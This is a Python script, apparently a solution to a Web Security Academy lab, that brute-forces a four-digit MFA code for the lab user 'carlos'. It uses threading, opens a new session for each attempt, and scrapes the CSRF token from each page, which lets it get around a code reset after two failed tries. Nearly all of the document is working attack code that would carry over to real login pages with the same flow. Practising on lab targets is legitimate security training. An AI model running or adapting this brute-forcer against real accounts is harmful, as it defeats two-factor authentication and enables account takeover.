"""
	•	Script brute-forces a 4-digit MFA code (0000–9999) for the user carlos.
	•	The application resets the MFA code after two failed attempts, preventing normal brute-force attacks.
	•	The site uses CSRF tokens and unique sessions, so the script first sends a GET request to extract the CSRF token from the login page.
	•	It then performs the first login step using valid credentials (carlos : montoya).
	•	Another GET request retrieves a new CSRF token from the MFA page (/login2).
	•	A POST request submits the MFA code attempt with the new CSRF token.
	•	Threads are used to send parallel requests, each creating a new session and tokens.
	•	This allows many MFA codes to be tested before the system resets the verification code.
	•	When a valid code is found, the script prints the successful MFA code.
"""

import requests, sys
from threading import Thread
from time import sleep
from bs4 import BeautifulSoup

def get_csrf(response):
    soup = BeautifulSoup(response, 'html.parser')
    csrf_token = soup.find('input', {"name": "csrf"})
    if csrf_token:
        return csrf_token['value']
    else:
        print("No CSRF Token found")

def send_request(url, mfa_code):
    print(f'Trying code: {mfa_code}')
    session = requests.session()
    login1_get_response = session.get(f'{url}/login')
    login1_csrf_token = get_csrf(login1_get_response.text)
    login_creds = {
        'username': 'carlos',
        'password': 'montoya',
        'csrf': login1_csrf_token
    }
    r = session.post(f'{url}/login', data=login_creds)

    login2_get_response = session.get(f'{url}/login2')
    login2_csrf_token = get_csrf(login2_get_response.text)
    payload = {
        'mfa-code': mfa_code,
        'csrf': login2_csrf_token
    }
    response = session.post(f'{url}/login2', data=payload)
    if 'Incorrect security code' not in response.text:
        print(f"Found valid mfa code: {mfa_code}")

    
url = 'https://0adf00e604394659811b169f002f00df.web-security-academy.net'
for code in range(0, 10000):
    thread = Thread(target=send_request, args=(url, f'{code:04d}'))
    thread.start()

    sleep(0.2)